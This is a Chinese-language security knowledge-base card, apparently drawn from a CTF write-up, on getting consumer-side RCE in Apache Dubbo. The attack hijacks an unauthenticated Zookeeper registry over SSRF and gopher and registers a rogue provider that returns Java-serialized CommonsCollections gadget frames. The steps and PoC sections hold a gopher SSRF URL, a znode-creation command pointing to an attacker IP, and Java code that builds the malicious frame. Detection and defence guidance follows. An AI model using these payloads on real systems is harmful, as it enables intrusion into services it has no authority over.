---
id: web-java-deser-dubbo-registry-hijack-rogue-provider-consumer-rce
title: Dubbo 注册中心被控 → Rogue Provider 伪造响应：Consumer 按 serialization id=3 做 Java 原生反序列化 RCE（SSRF/gopher 打未授权 Zookeeper）
type: scenario
domain: web
path: web/java/deserialization
technique: dubbo-registry-hijack-rogue-provider-consumer-deserialization
tags:
- java
- dubbo
- zookeeper
- registry
- rogue-provider
- consumer
- deserialization
- java-serialization
- ssrf
- gopher
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V908
  verified_at: '2026-11-17T15:25:48+08:00'
  notes: 已对照原文与全部6张图核对并修正1处：图02/03 调试栈显示 CodecSupport.getSerialization url 含 serialization=java、id=3→JavaSerialization@7854、ID_SERIALIZATIONNAME_MAP size=14，与卡内 id=3 校验细节一致；图04 socat 抓包首包 length=49（from 0 to 48 握手）、图05 gopher 双重编码 curl 与 zkCli ls /dubbo，图06 zkCli create /dubbo/dubbo.service.DemoService/providers/dubbo%3A%2F%2F139.199.203.253%3A20890...serialization%3Djava 均与原文一致。修正：原文 exp 帧头 0x80|0x20|3 按 Dubbo 常量是 FLAG_REQUEST(0x80)|FLAG_EVENT(0x20)|序列化 ID 3，卡内原注释误标为『响应标志』，已改为原文 exp 原样并新增一段说明请求/事件分支与响应分支都经 CodecSupport.deserialize 反序列化、文章未展示最终 RCE 截图（作者改用 PHP-FPM 非预期解，confidence medium 恰当）。dedup：与 readThrowable 隐式 toString、hessian provider 参数、http-httpinvoker 均为不同 sink/方向，httpinvoker 为 related，非同链；force 新增成立。未验证点：PoC 未执行；原文无受影响版本，未设 versions。
url: /docs/web/java/deserialization/web-java-deser-dubbo-registry-hijack-rogue-provider-consumer-rce/
draft: false
kb_aliases:
- Rogue-Dubbo
- Dubbo consumer 反序列化
- Dubbo 注册中心劫持
- Zookeeper 未授权改写 provider
- serialization id 3
- gopher 打 Zookeeper
- Dubbo consumer RCE
---

## 一句话结论

Dubbo 的 Consumer 会从注册中心（Zookeeper）读取 Provider 地址并向其发起 RPC 调用，并把 Provider **响应体**按响应头里的序列化 ID 反序列化；只要能控制注册中心（如 SSRF/gopher 打未授权的 2181 端口）并向 `/dubbo/<接口>/providers/` 注入一个指向攻击者的 Provider URL（带 `serialization=java`），Consumer 就会连到 Rogue Provider，攻击者回写序列化 ID 为 3（Java 原生序列化）的 Dubbo 帧（原文 exp 为 `0x80|0x20|3`，即请求/事件标志位+ID 3；响应分支同理按帧头 ID 选择反序列化器），Consumer 端 `ObjectInputStream.readObject` 触发 CommonsCollections 等 gadget 链，实现消费者侧 RCE。

## 原理

- **Dubbo 的注册与订阅**：Provider 启动后把自身地址注册到 Registry（本例 Zookeeper）的 `/dubbo/<接口全名>/providers/<URL编码的provider URL>` 节点；Consumer 订阅该路径，节点变化时收到通知并据此建立与 Provider 的直连。注册中心是 Consumer 信任的“地址簿”，控制它就能把 Consumer 引向任意主机。
- **响应反序列化**：Dubbo 默认使用自定义协议（magic `0xdabb`）与 Hessian2 序列化，但协议头第 3 字节的低 5 位是**序列化 ID**，由发送方指定。`DubboCodec.decodeBody` 用 `byte proto = (byte)(flag & 31)` 取出 ID 后调用 `CodecSupport.deserialize` → `getSerialization(url, proto)`：ID=3 对应 `JavaSerialization`，即 `ObjectInputStream.readObject` 原生反序列化。
- **序列化 ID 的一致性校验**：`getSerialization` 中有校验——若 ID 属于 3/7/4（java/原生相关），要求 URL 参数 `serialization` 与该 ID 的映射名一致（如 `serialization=java`），否则抛 `Unexpected serialization id`。因此伪造的 Provider URL 必须显式携带 `serialization=java`，Consumer 才会接受 ID=3 的响应。这是该链的关键细节。
- **Rogue Provider**：攻击者按 Dubbo 协议构造帧——16 字节 header（magic `0xdabb`、第 3 字节 flag 的低 5 位为序列化 ID=3，原文 exp 同时置 `0x80`/`0x20` 标志位、request id、body 长度）+ body（`ObjectOutputStream` 序列化的 gadget 对象）。Consumer 收到后在 `decodeBody` 中按帧头 low-5-bit 选择 `CodecSupport.deserialize`，直接触发 gadget。
- **关于 exp 帧头 `0x80|0x20|3` 的准确语义**：按 Dubbo 常量 `FLAG_REQUEST=0x80`、`FLAG_EVENT=0x20`、序列化 ID 取低 5 位，原文 exp 这一帧实为「请求+事件+Java 序列化」标志组合（响应帧通常只带序列化 ID 与状态码），会被 `decodeBody` 的请求/事件分支用 `CodecSupport.deserialize` 处理；原文正文把这部分描述为 provider 返回数据的解析。两种分支的序列化 ID 都来自攻击者可控帧头，反序列化 sink 相同，但文章未展示最终 RCE/flag 截图（作者中途改用环境里的 PHP-FPM 非预期解），复现时需按目标 Dubbo 版本的 `decodeBody` 分支与 `decodeEventData` 体格式核对。
- **gopher 打 Zookeeper**：Zookeeper 默认无认证（或弱 ACL），2181 端口暴露时可直接读写 znode。SSRF 支持 gopher 时，需要在 payload 前拼接 ZK 的**连接握手包**（connect request，约 48 字节，含协议版本、lastZxid、timeout、sessionId、passwd），之后才能发送 `create` 等请求；同一个 TCP 连接上会话保持。文章通过 socat 转发 ZK 抓包观察每个包的字节序列，照抄握手包后用 `gopher://127.0.0.1:2181/_` 发送，并对字节做双重 URL 编码（`%25xx`）以穿过 SSRF 的两次解码。
- **为什么需要“控制注册中心”**：Provider 地址由注册中心下发给 Consumer，仅能访问 Consumer 的 RPC 端口无法改变地址；一旦注册中心被写入伪造节点，Consumer 会主动连接攻击者，攻击面从“猜服务”变成“被动收连接”。
- **非预期路径（同一前提）**：Dubbo 的 ScriptRouter（脚本路由规则）也注册在注册中心，控制 ZK 后写入带脚本的路由规则同样会在 Consumer 执行脚本（JSR-223），是控制注册中心后的另一条 RCE 路径。

## 触发条件

- 目标环境使用 Dubbo + Zookeeper（或其它可被未授权访问/弱 ACL 的注册中心），Consumer 订阅了可被篡改的接口路径。
- 攻击者可触达注册中心：直接网络可达，或存在支持 gopher 的 SSRF（本例为 SSRF 入口）。
- Consumer 使用默认协议并允许协商到 Java 序列化（伪造 URL 带 `serialization=java`，环境存在可用 gadget，如 CommonsCollections）。
- 攻击者的 Rogue Provider 可被 Consumer 网络连通（反向连接），并能维持一次响应交互。

## 利用步骤

1. 确认 SSRF 支持 gopher：`?url=gopher://127.0.0.1:2181/_...`，用 DNS/回显或错误差异判断是否发出原始 TCP 数据。
2. 抓 ZK 协议：`socat -v -x tcp-listen:9993,fork tcp-connect:127.0.0.1:2181` + `zkCli -server 127.0.0.1:9993`，记录连接握手包（from 0 to ~48）和 `ls /` 请求的字节序列；或本机搭 ZK 直接用 zkCli 观察。
3. 通过 SSRF 写入伪造 Provider 节点（对原始字节双重 URL 编码）：
   ```text
   create /dubbo/dubbo.service.DemoService/providers/dubbo%3A%2F%2F<攻击IP>%3A20890%2Fdubbo.service.DemoService%3Fanyhost%3Dtrue%26application%3Ddubbo-provider%26dubbo%3D2.0.2%26interface%3Ddubbo.service.DemoService%26methods%3DsayHello%26serialization%3Djava%26side%3Dprovider%26version%3D1.0.0 <数据>
   ```
   注意 URL 参数必须含 `serialization=java`，否则 Consumer 会拒绝 ID=3 响应。
4. 在攻击机起 Rogue Provider（监听 20890），对每个连接回写构造好的响应帧：
   ```java
   byte[] header = new byte[16];
   Bytes.short2bytes((short) 0xdabb, header);           // magic
   header[2] = (byte) (0x80 | 0x20 | 3);                // 原文 exp 原样：FLAG_REQUEST|FLAG_EVENT|序列化 ID 3
   Bytes.long2bytes(new Random().nextInt(100000000), header, 4); // request id
   Object o = CC5.getObj();                              // 任意可用 gadget（如 CommonsCollections5）
   ByteArrayOutputStream bos = new ByteArrayOutputStream();
   ObjectOutputStream oos = new ObjectOutputStream(bos);
   oos.writeByte(1);                                     // 与 Dubbo 响应体格式对齐
   oos.writeObject(o);
   Bytes.int2bytes(bos.size(), header, 12);              // body 长度
   // 写出 header + bos.toByteArray() 到 socket 并关闭
   ```
5. Consumer 收到响应后解码并 `readObject`，gadget 执行命令；验证可用 DNS/回连或命令输出回调。
6. 清理：删除伪造的 provider 节点，避免持续影响（学术/授权测试场景）。

## PoC

```text
# SSRF gopher 访问 ZK（payload 为 ZK 连接握手 + 请求，需按抓包字节构造并双重编码）
?url=gopher://127.0.0.1:2181/_%2500%2500%2500%252d...%252f%2500
```

```java
// Rogue Provider 响应帧（原文 exp 核心）
byte[] header = new byte[16];
Bytes.short2bytes((short) 0xdabb, header);
header[2] = (byte) ((byte) 0x80 | 0x20 | 3);   // 原文 exp 原样：FLAG_REQUEST(0x80)|FLAG_EVENT(0x20)|Java 序列化 ID=3
Bytes.long2bytes(new Random().nextInt(100000000), header, 4);
Object o = CC5.getObj();                       // CommonsCollections5 gadget
ByteArrayOutputStream b = new ByteArrayOutputStream();
ObjectOutputStream oos = new ObjectOutputStream(b);
oos.writeByte(1);
oos.writeObject(o);
Bytes.int2bytes(b.size(), header, 12);
// socket 输出 header + body
```

说明：原文为 CTF 题解，给出了完整 exp 思路与代码，但文章内未展示最终 RCE/flag 截图，故 confidence 定为 medium；gopher 握手与节点写入需按目标 ZK 版本和 SSRF 解码层数调整。本会话未执行任何 PoC。

## 变体与关联

- **Provider 侧反序列化对照**：Dubbo Provider 对 RPC 参数（Hessian2）反序列化也有历史 RCE（如 CVE-2020-1948 一类），与本卡方向相反——本卡打的是 Consumer 对**响应**的处理。
- **其它反序列化入口**：`readThrowable` 的隐式 toString（伪造响应帧打客户端）是另一条 consumer 侧链，不依赖 serialization id=3，但同样可由 Rogue Provider 触发。
- **注册中心变体**：Nacos、Redis、ZooKeeper 等注册中心未授权/弱口令被控制后，均可改写 provider 地址；利用方式随注册中心协议变化。
- **ScriptRouter 非预期**：控制注册中心后写脚本路由规则，可在 Consumer 执行脚本（需环境存在脚本引擎），与 Rogue Provider 同前提不同 sink。
- 关联：[[web-java-deser-hessian-dubbo-provider-argument-deserialization-rce]]、[[web-java-deser-dubbo-readthrowable-implicit-tostring]]、[[web-java-deser-hessian-dubbo-serialization-id-kryo-fst-rce]]、[[web-java-component-zookeeper-admin-ip-auth-bypass]]。

## 检测与防御

- **检测**：注册中心出现非常规 provider/路由节点或节点值指向外部 IP；ZK 四字命令/客户端来源异常；Consumer 出站连接指向非已知 Provider 地址；Dubbo 响应头序列化 ID 异常（3/7/4）与未知序列化协商；Consumer 侧出现 `ObjectInputStream` 反序列化告警/RASP 命中。
- **防御**：注册中心开启认证与 ACL（ZK Digest ACL、Nacos 鉴权），禁止 2181 等端口对非可信网络暴露；Dubbo 开启序列化安全校验/白名单（升级到含 serialize-check 的版本并设置 `serialize.check.status`，禁止 java 原生序列化）；固定 provider 地址或双向 TLS；SSRF 入口做协议/目标白名单（禁止 gopher）；对 consumer 出站流量做域名/IP 白名单。
